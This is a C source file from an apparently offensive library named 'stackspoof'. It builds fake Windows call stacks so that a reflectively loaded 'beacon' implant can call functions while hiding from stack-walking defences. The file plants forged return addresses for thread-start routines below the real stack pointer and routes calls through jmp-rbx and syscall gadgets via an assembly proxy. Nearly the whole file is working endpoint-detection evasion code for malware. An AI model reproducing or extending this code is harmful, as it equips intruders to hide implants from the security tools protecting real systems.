#include <stackspoof/stackspoof.h>
#include <stackspoof/spoof_config.h>
#include <stackspoof/anchor_cache.h>

#if defined(_MSC_VER)
#  include <intrin.h>
#endif

/* The fake frame is carved out of THIS thread's real stack just below the
 * current frame. This deliberately avoids a thread-local buffer: the beacon is
 * normally a *reflectively mapped* DLL, where the loader never initialises the
 * TLS directory, so `__declspec(thread)` / `__thread` storage would be invalid. */
#define SPOOF_FAKE_STACK_MARGIN  0x2000u   /* 8 KiB below current RSP */

typedef void (*asm_proxy_fn_t)(
    SpoofContext*,
    void*,
    uint32_t,
    const uint64_t*,
    const uint64_t*,
    uint32_t,
    uint64_t*
);

/* Forward declarations — implemented in asm/proxy_trampoline.asm. */
extern void asm_proxy(void);
extern void spoof_fixup(void);

static uintptr_t spoof_current_sp(void) {
#if defined(_MSC_VER)
    return (uintptr_t)_AddressOfReturnAddress();
#else
    uintptr_t sp;
    __asm__ volatile("mov %%rsp, %0" : "=r"(sp));
    return sp;
#endif
}

static spoof_status_t build_context(SpoofContext* ctx,
                                    const anchor_cache_entry_t* cache,
                                    uint32_t arg_count) {
    /* Compute how much space above fake_top we need:
     *   shadow space (0x20) + stack args (arg_count-4)*8 (if >4) + 2 retaddrs
     */
    size_t stack_args = (arg_count > 4) ? (arg_count - 4) : 0;
    size_t need_above = 0x20 + stack_args * 8 + 16;

    if (need_above > SPOOF_FAKE_STACK_SIZE) {
        return SPOOF_ERR_FAKE_STACK_TOO_SMALL;
    }

    /* Carve the fake frame out of the real stack, SPOOF_FAKE_STACK_MARGIN
     * bytes below the current RSP, 16-byte aligned. */
    uintptr_t sp  = spoof_current_sp();
    uintptr_t top = (sp - SPOOF_FAKE_STACK_MARGIN) & ~(uintptr_t)15;

    if (top >= sp || top + need_above >= sp) {
        /* Should never happen: margin is far larger than need_above. */
        return SPOOF_ERR_FAKE_STACK_TOO_SMALL;
    }

    /* Populate the region ABOVE fake_top:
     *   [top + 0x00 .. top + 0x1f]         = shadow space (zeros)
     *   [top + 0x20 .. top + 0x20+N]       = stack args (copied by asm_proxy)
     *   [top + 0x20 + N .. top + 0x20+N+15] = retaddr_base, retaddr_rtl
     */
    uint8_t* p = (uint8_t*)top;

    /* Zero the shadow space. asm_proxy does this too, but doing it here
     * means the stack is well-defined even before the proxy starts. */
    for (size_t i = 0; i < 0x20; i++) p[i] = 0;

    /* Stack args themselves are copied by asm_proxy — no need to touch
     * them here. */

    /* Place retaddr_base and retaddr_rtl after the stack args. */
    uint8_t* after_args = p + 0x20 + stack_args * 8;
    *(uint64_t*)(after_args + 0) = cache->retaddr_base_thread_init_thunk;
    *(uint64_t*)(after_args + 8) = cache->retaddr_rtl_user_thread_start;

    /* Fill SpoofContext. */
    ctx->fake_stack_top  = (uint64_t)top;
    ctx->retaddr_rtl     = cache->retaddr_rtl_user_thread_start;
    ctx->retaddr_base    = cache->retaddr_base_thread_init_thunk;
    ctx->jmp_rbx_gadget  = cache->jmp_rbx_gadget;
    ctx->syscall_gadget  = cache->syscall_ret_gadget;
    ctx->mode            = SPOOF_MODE_CALL;  /* default; spoof_call_ex can change */
    ctx->syscall_number  = 0;
    ctx->arg_count       = arg_count;
    ctx->float_count     = 0;
    ctx->fixup_addr      = (uint64_t)(uintptr_t)&spoof_fixup;
    ctx->flags           = 0;
    ctx->pad0            = 0;
    ctx->real_stack_slot = 0;
    for (int i = 0; i < 6; i++) ctx->reserved[i] = 0;

    return SPOOF_OK;
}

/* ============================================================================
 *  Internal: invoke the proxy
 * ============================================================================ */

static void invoke_proxy(SpoofContext* ctx,
                         void*         target,
                         uint32_t      arg_count,
                         const uint64_t* args,
                         const uint64_t* float_args,
                         uint32_t      float_count,
                         uint64_t*     out_result) {
    asm_proxy_fn_t fn = (asm_proxy_fn_t)asm_proxy;
    fn(ctx, target, arg_count, args, float_args, float_count, out_result);
}

/* ============================================================================
 *  spoof_call — simple form
 * ============================================================================ */

spoof_status_t SPOOF_CALL spoof_call(void* target,
                                     uint32_t arg_count,
                                     const uint64_t* args,
                                     uint64_t* out_result) {
    /* ---- 1. Validate arguments ---- */
    if (!target) return SPOOF_ERR_NULL_TARGET;
    if (arg_count > SPOOF_MAX_ARGS) return SPOOF_ERR_ARG_COUNT_TOO_HIGH;
    if (arg_count > 0 && !args) return SPOOF_ERR_NULL_ARGS;

    /* ---- 2. Ensure the engine is initialized ---- */
    if (!spoof_engine_is_ready()) {
        spoof_status_t st = spoof_engine_init(NULL);
        if (st != SPOOF_OK) return st;
    }

    /* ---- 3. Fetch anchors from cache ---- */
    anchor_cache_entry_t cache;
    spoof_status_t st = anchor_cache_get(&cache);
    if (st != SPOOF_OK) return st;

    /* ---- 4. Build SpoofContext ---- */
    SpoofContext ctx;
    st = build_context(&ctx, &cache, arg_count);
    if (st != SPOOF_OK) return st;

    /* ---- 5. Invoke proxy ---- */
    invoke_proxy(&ctx, target, arg_count, args,
                 NULL, 0, out_result);

    return SPOOF_OK;
}

/* ============================================================================
 *  spoof_call_ex — extended form (with XMM and flags)
 * ============================================================================ */

spoof_status_t SPOOF_CALL spoof_call_ex(const spoof_call_args_t* call_args) {
    if (!call_args) return SPOOF_ERR_INVALID_ARG;

    void* target = call_args->target;
    if (!target) return SPOOF_ERR_NULL_TARGET;

    uint32_t int_count   = call_args->int_count;
    uint32_t float_count = call_args->float_count;

    if (int_count > SPOOF_MAX_ARGS) return SPOOF_ERR_ARG_COUNT_TOO_HIGH;
    if (float_count > SPOOF_MAX_FLOAT_ARGS) return SPOOF_ERR_ARG_COUNT_TOO_HIGH;
    if (int_count > 0 && !call_args->int_args) return SPOOF_ERR_NULL_ARGS;
    if (float_count > 0 && !call_args->float_args) return SPOOF_ERR_NULL_ARGS;

    /* ---- 1. Ensure initialized ---- */
    if (!spoof_engine_is_ready()) {
        spoof_status_t st = spoof_engine_init(NULL);
        if (st != SPOOF_OK) return st;
    }

    /* ---- 2. Fetch cache ---- */
    anchor_cache_entry_t cache;
    spoof_status_t st = anchor_cache_get(&cache);
    if (st != SPOOF_OK) return st;

    /* ---- 3. Build context ---- */
    SpoofContext ctx;
    st = build_context(&ctx, &cache, int_count);
    if (st != SPOOF_OK) return st;

    /* Propagate float_count and per-call flags. */
    ctx.float_count = float_count;
    ctx.flags       = call_args->flags;

    /* Handle SPOOF_FLAG_PREFER_SYSCALL — if the target is a known NT API
     * and the syscall gadget was found, switch to SYSCALL mode. */
    if ((call_args->flags & SPOOF_FLAG_PREFER_SYSCALL) &&
        cache.syscall_ret_gadget != 0) {
        /* SYSCALL mode is not fully implemented in this version.
         * For now, fall back to CALL mode (log a warning). */
        SPOOF_LOG_WARN("spoof_call_ex: SYSCALL mode requested but not yet "
                       "implemented; falling back to CALL mode");
    }

    /* ---- 4. Invoke proxy ---- */
    invoke_proxy(&ctx, target, int_count,
                 call_args->int_args,
                 call_args->float_args,
                 float_count,
                 call_args->out_result);

    return SPOOF_OK;
}
